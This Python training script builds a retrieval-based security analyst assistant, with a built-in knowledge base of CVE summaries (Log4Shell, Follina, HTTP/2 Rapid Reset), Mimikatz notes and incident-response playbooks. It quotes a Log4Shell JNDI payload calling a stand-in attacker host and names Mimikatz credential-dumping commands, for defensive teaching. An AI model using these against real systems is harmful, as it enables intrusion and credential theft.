# Stage 4 Milestone — Security Analyst Assistant
#
# A fully interactive RAG-based assistant that works with any LLM provider.
# Set ONE of these in the terminal in which you start this script:
#   ANTHROPIC_API_KEY   (Claude)
#   OPENAI_API_KEY      (OpenAI)
#   GOOGLE_API_KEY      (Gemini)
#   OLLAMA_MODEL        (a local model, no key)
#   PowerShell:      $env:ANTHROPIC_API_KEY="your-key-here"
#   Command Prompt:  set ANTHROPIC_API_KEY=your-key-here
#   Mac/Linux:       export ANTHROPIC_API_KEY="your-key-here"
# Without any of them it still retrieves, and prints the best chunk instead of an answer.
#
# Run normally:      python security_assistant.py
# Interactive mode:  python security_assistant.py --interactive

import os
import sys
import numpy as np
from typing import List, Dict
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.metrics.pairwise import cosine_similarity
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
sys.path.append("..")  # the training site runs a temporary copy, started in this folder
from llm_client import get_client

print("=" * 65)
print("  STAGE 4 MILESTONE: SECURITY ANALYST ASSISTANT")
print("=" * 65)

provider, client = get_client()

# ── Knowledge Base ────────────────────────────────────────────────────────────
KNOWLEDGE_BASE = {
    "CVE-2021-44228 (Log4Shell)": """
Apache Log4j2 (CVE-2021-44228) — Critical CVSS 10.0
Vulnerability: JNDI injection via log message contents.
Attack: ${jndi:ldap://attacker.com/x} in any logged field can trigger remote class loading.
Products: Any Java app using Log4j2 2.0-beta9 through 2.14.1.
Fix: Upgrade to 2.17.1+. If you cannot upgrade yet, remove the JndiLookup class from the log4j-core jar.
Detection: Outbound LDAP from app servers. ${jndi: patterns in HTTP logs.
""",
    "CVE-2022-30190 (Follina)": """
Microsoft MSDT (CVE-2022-30190) — High CVSS 7.8
Vulnerability: Remote code execution when a program such as Word calls MSDT through the ms-msdt: URL protocol.
Attack: Malicious .docx loads a remote HTML file that calls ms-msdt: and runs PowerShell. No macros required.
Products: Windows 7 to 11, Windows Server 2008 R2 to 2022.
Fix: Windows updates of June 2022 or later. Workaround: delete the ms-msdt key under HKEY_CLASSES_ROOT.
Detection: msdt.exe spawned as child of Office processes.
""",
    "CVE-2023-44487 (HTTP/2 Rapid Reset)": """
HTTP/2 Rapid Reset DDoS (CVE-2023-44487) — High CVSS 7.5
Vulnerability: HTTP/2 stream cancellation causes server resource exhaustion.
Attack: RST_STREAM right after each request. Cancelled streams do not count towards the concurrent stream limit.
Products: HTTP/2 servers, for example nginx, Apache Tomcat, .NET and Go.
Fix: Update the server (nginx 1.25.3+, Tomcat 10.1.14+, Go 1.21.3+). Close connections that reset too many streams.
Detection: High RST_STREAM rates, for example over 100 requests on a connection with more than half cancelled.
""",
    "Mimikatz & Credential Dumping": """
Mimikatz — Credential Dumping (MITRE T1003)
Extracts plaintext passwords, NTLM hashes, Kerberos tickets from LSASS memory.
Techniques: sekurlsa::logonpasswords, lsadump::dcsync, kerberos::golden.
Detection: LSASS access by non-system processes (Sysmon ID 10), unexpected lsass.dmp files,
domain replication from non-DC (Event ID 4662).
Mitigations: Credential Guard, disable WDigest, Protected Users group, LSA protection.
""",
    "Phishing Response Runbook": """
Phishing Incident Response
1. TRIAGE: Preserve original headers, extract IOCs (sender domain, links, attachment hashes).
2. CONTAINMENT: Block sender at email gateway, quarantine similar emails.
3. SCOPE: Search mail logs for all recipients of same campaign.
4. NOTIFICATION: Alert all recipients within 1 hour.
5. REMEDIATION: Reset credentials if opened, scan endpoint.
Time targets: Triage <15 min, Containment <1 hr, Notification <1 hr.
""",
    "MITRE ATT&CK Quick Reference": """
Common MITRE ATT&CK Techniques:
T1190 - Exploit Public-Facing Application
T1059.001 - PowerShell execution
T1003 - OS Credential Dumping (Mimikatz)
T1021.002 - SMB/Windows Admin Shares (lateral movement)
T1078 - Valid Accounts (credential misuse)
T1486 - Data Encrypted for Impact (ransomware)
T1566 - Phishing (initial access)
T1071 - Application Layer Protocol (C2 over HTTP/HTTPS/DNS)
T1027 - Obfuscated Files or Information (base64, packing)
T1053 - Scheduled Task/Job (persistence)
T1110 - Brute Force
""",
    "Ransomware Response Playbook": """
Ransomware Incident Response
Phase 1 (0-30 min): Confirm indicators, identify Patient Zero, assess blast radius. Do NOT reboot.
Phase 2 (30 min-2 hr): Isolate via VLAN, disable accounts, block C2 IPs/domains at perimeter.
Phase 3 (2-24 hr): Remove ransomware, reset all credentials, patch initial access vector.
Phase 4 (1-7 days): Restore from verified clean backups, prioritise critical systems.
Phase 5: Root cause analysis, update detection rules, test backup restoration.
""",
}


# ── RAG Engine ────────────────────────────────────────────────────────────────
class RAGEngine:
    def __init__(self, docs: Dict[str, str]):
        self.chunks: List[str] = []
        self.sources: List[str] = []
        for name, text in docs.items():
            words = text.split()
            # 100-word chunks with 20 words of overlap: the embedding model reads 256 tokens at most
            for i in range(0, len(words), 80):
                chunk = ' '.join(words[i:i + 100])
                # A short tail is already in the previous chunk. A short document is kept.
                if i == 0 or len(chunk.split()) > 20:
                    self.chunks.append(chunk)
                    self.sources.append(name)
        self._build_index()

    def _build_index(self):
        # Index the title with the text: a name such as Follina is only in the title
        texts = [f"{source}: {chunk}" for source, chunk in zip(self.sources, self.chunks)]

        # Keywords (TF-IDF) find exact names and numbers, such as CVE-2023-44487
        self._tfidf = TfidfVectorizer(stop_words='english', ngram_range=(1, 2))
        self._keywords = self._tfidf.fit_transform(texts)

        # Vectors find the same meaning in other words
        self._model = None
        try:
            from sentence_transformers import SentenceTransformer
            model = SentenceTransformer('all-MiniLM-L6-v2')
            self._embeddings = model.encode(texts)
            self._model = model
            print(f"Indexed {len(self.chunks)} chunks (sentence-transformers + TF-IDF)")
        except (ImportError, OSError):  # not installed, or the model cannot be downloaded
            print(f"Indexed {len(self.chunks)} chunks (TF-IDF fallback)")

    def retrieve(self, query: str, k: int = 4) -> List[Dict]:
        scores = cosine_similarity(self._tfidf.transform([query]), self._keywords)[0]
        if self._model is not None:
            # The embedding model alone mixes up CVE numbers, so keywords count double
            scores = cosine_similarity(self._model.encode([query]), self._embeddings)[0] + 2 * scores
        top = np.argsort(-scores)[:k]
        # 0.05 drops only chunks with nothing in common. Weak matches still reach the
        # LLM, and the system prompt tells it to say when the answer is missing.
        return [{'text': self.chunks[i], 'source': self.sources[i], 'score': float(scores[i])}
                for i in top if scores[i] > 0.05]


# ── Assistant ─────────────────────────────────────────────────────────────────
class SecurityAssistant:
    SYSTEM = """You are an expert cybersecurity analyst assistant.
Answer questions ONLY based on the provided context documents.
If information is not in the context, say so — do not hallucinate.
Format answers clearly with bullet points where appropriate.
Always cite which document your answer comes from.
Keep every answer under 250 words."""

    def __init__(self):
        self.rag = RAGEngine(KNOWLEDGE_BASE)
        self.history: List[Dict] = []

    def ask(self, question: str) -> str:
        retrieved = self.rag.retrieve(question, k=4)
        if not retrieved:
            return "I couldn't find relevant information in the knowledge base."

        context = "\n\n".join([f"[{r['source']}]\n{r['text']}" for r in retrieved])
        user_msg = f"Context:\n{context}\n\nQuestion: {question}"

        if client is None:
            answer = (f"[No API key set]\n"
                      f"Retrieved from: {', '.join(dict.fromkeys(r['source'] for r in retrieved))}\n"
                      f"Top chunk: {retrieved[0]['text'][:200]}...")
        else:
            # The last three question/answer pairs, then this question with its context
            answer = client.chat(
                system=self.SYSTEM,
                messages=self.history[-6:] + [{"role": "user", "content": user_msg}],
                max_tokens=1200,
            )
        # Remember the question and the answer, not the context: it would grow every turn
        self.history.append({"role": "user", "content": question})
        self.history.append({"role": "assistant", "content": answer})
        return answer


# ── Demo & Interactive modes ──────────────────────────────────────────────────
def run_demo(assistant: SecurityAssistant):
    questions = [
        "What is Log4Shell and how does it work?",
        "How do I detect if Log4Shell was exploited on my servers?",
        "What MITRE ATT&CK technique covers ransomware encryption?",
        "Walk me through the first steps of responding to a phishing incident.",
        "What is CVE-2023-44487 and how do I detect it?",
    ]
    for q in questions:
        print(f"\n{'-'*60}\nQ: {q}")
        print(f"\nA: {assistant.ask(q)}")


def run_interactive(assistant: SecurityAssistant):
    print(f"\nInteractive mode (provider: {provider})")
    print("Commands: /quit to exit\n")
    while True:
        try:
            question = input("You: ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if not question:
            continue
        if question.lower() in ('/quit', 'exit', 'quit'):
            break
        print(f"\nAssistant: {assistant.ask(question)}\n")


# ── Entry point ────────────────────────────────────────────────────────────────
assistant = SecurityAssistant()

if len(sys.argv) > 1 and sys.argv[1] == '--interactive':
    run_interactive(assistant)
else:
    run_demo(assistant)
    print("\n" + "=" * 65)
    print("  MILESTONE COMPLETE")
    print("=" * 65)
    print("\nTo run interactively:")
    print("  python security_assistant.py --interactive")
    print("\nTo add your own documents:")
    print("  Add entries to the KNOWLEDGE_BASE dict at the top of this file.")
